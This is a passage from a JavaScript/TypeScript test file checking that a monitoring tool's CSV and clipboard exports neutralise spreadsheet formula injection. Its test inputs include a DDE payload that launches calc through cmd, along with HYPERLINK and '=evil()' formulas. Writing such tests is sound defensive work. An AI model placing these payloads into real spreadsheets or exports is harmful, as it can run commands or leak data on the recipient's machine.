  it("leaves ordinary names, and numbers, as they are (counter-examples)", () => {
    expect(spreadsheetText("app01")).toBe("app01");
    expect(spreadsheetText("SIM - compellent - 2")).toBe("SIM - compellent - 2");
  });

  it("marks the file INCOMPLETE from the export's own flag, not from the words of its note", () => {
    // A series that failed after its last point is incomplete while missing nothing counted, and the note is a
    // sentence that may be reworded - neither is what the file name should hang on.
    const exp: XbotExport = {
      name: "CPU of app01", header: ["Time", "app01"], rows: [[1790200800000, 12]],
      complete: false, missing: 0, note: "1 point - the service sent no more.", json: {},
    };
    return csvOf(exp).then(({ name }) => expect(name).toContain("-INCOMPLETE"));
  });

  it("leaves a signed number as it reads, since the apostrophe would be in the cell", () => {
    // Taken from a real export of a comparison: a delta says both its number and its percentage, so the cell is
    // two numbers with a comma between - the shape the first attempt at this missed.
    expect(spreadsheetText("+18600 IOPS, +728 %")).toBe("+18600 IOPS, +728 %");
    expect(spreadsheetText("-5.2 %")).toBe("-5.2 %");
    expect(spreadsheetText("+12 %")).toBe("+12 %");
    expect(spreadsheetText("-3 GiB")).toBe("-3 GiB");
    expect(spreadsheetText("-1,5 ms")).toBe("-1,5 ms");
    expect(spreadsheetText("-42")).toBe("-42");
  });

  it("still guards everything that only starts like a number", () => {
    expect(spreadsheetText("-1+2")).toBe("'-1+2");
    expect(spreadsheetText("-2+3+cmd|' /C calc'!A0")).toBe("'-2+3+cmd|' /C calc'!A0");
    expect(spreadsheetText('+HYPERLINK("x")')).toBe('\'+HYPERLINK("x")');
    expect(spreadsheetText("=1-2")).toBe("'=1-2");
    // a comma does not open the door: every part must be a number of its own
    expect(spreadsheetText("-1, =SUM(A1)")).toBe("'-1, =SUM(A1)");
    expect(spreadsheetText("+1 IOPS, -2+3")).toBe("'+1 IOPS, -2+3");
    // a tab or a line return stays guarded whatever follows it, number or not
    expect(spreadsheetText("\t-5")).toBe("'\t-5");
    expect(exportCellText(-5)).toBe("-5");
    const tsv = toTsv({ name: "t", header: ["=Name", "CPU"], rows: [["=evil()", -5]], complete: true, missing: 0, note: "", json: {} });
    expect(tsv.split("\n").slice(3)).toEqual(["'=Name\tCPU", "'=evil()\t-5"]);
  });

  it("pastes a name with a line break or a tab as one cell of text, never a new row or column with a formula", () => {
    const exp: XbotExport = {
      name: "t", header: ["=1+1", "Note"], rows: [['ok\n=HYPERLINK("http://x","y")', "a\t=1+1"], ["plain", 7]],
      complete: true, missing: 0, note: "", json: {},
    };
    const tsv = toTsv(exp);
    // read as a spreadsheet reads a paste: the table is its own two rows of two cells, none a formula
    // (counter-example: joined as they came, the break started a row whose first cell was a live formula)
    const cells = pastedCells(tsv).slice(3);
    expect(cells).toEqual([
      ["'=1+1", "Note"],
      ['ok\n=HYPERLINK("http://x","y")', "a\t=1+1"],
      ["plain", "7"],
    ]);
    expect(pastedCells(tsv).flat().some((cell) => /^[=+\-@]/.test(cell))).toBe(false);
    expect(tsv.split("\n").slice(3).join("\n")).toBe([
      "'=1+1\tNote",
      '"ok\n=HYPERLINK(""http://x"",""y"")"\t"a\t=1+1"',
      "plain\t7",
    ].join("\n"));
    // a quote alone is quoted too, so it never opens a field that swallows the cells after it
    expect(tsvField('"x')).toBe('"""x"');
    expect(tsvField("app01")).toBe("app01");
  });

  it("never starts a formula in the title or note lines of the clipboard either", () => {
    const exp: XbotExport = {
      name: "cpu\tby\nhour", header: ["A"], rows: [["b"]], complete: false, missing: 1,
      note: '=HYPERLINK("http://x","y"): the rest\tcould not be read.', json: {},
    };
    const [title, note] = toTsv(exp).split("\n");
    expect(title).toBe(`XorMon ${Label.XORBOT} - cpu by hour`);
    // counter-example: the note as it came started a formula on paste
    expect(note).toBe(`"'=HYPERLINK(""http://x"",""y""): the rest could not be read."`);
    // the CSV file stays as it was: quoted by RFC 4180, a formula start taken as text
    const csv = toCsv({ ...exp, rows: [['ok\n=HYPERLINK("http://x","y")']] }, ";", ".");
    expect(csv).toContain('"ok\n=HYPERLINK(""http://x"",""y"")"');
  });

  it("is marked INCOMPLETE in its name when its own sentence says so, and only then", async () => {
    const short: XbotExport = {
      name: "cpu heatmap", header: ["Object", "CPU"], rows: [["demo-a", 0]], complete: false, missing: 0,
      note: "36 of 146 objects - INCOMPLETE: only the first page was read.", json: {},
    };
    expect((await csvOf(short)).name).toMatch(/-INCOMPLETE\.csv$/);
    expect((await csvOf({ ...short, complete: true, note: "3 objects (complete)" })).name).not.toContain("INCOMPLETE");
  });
});
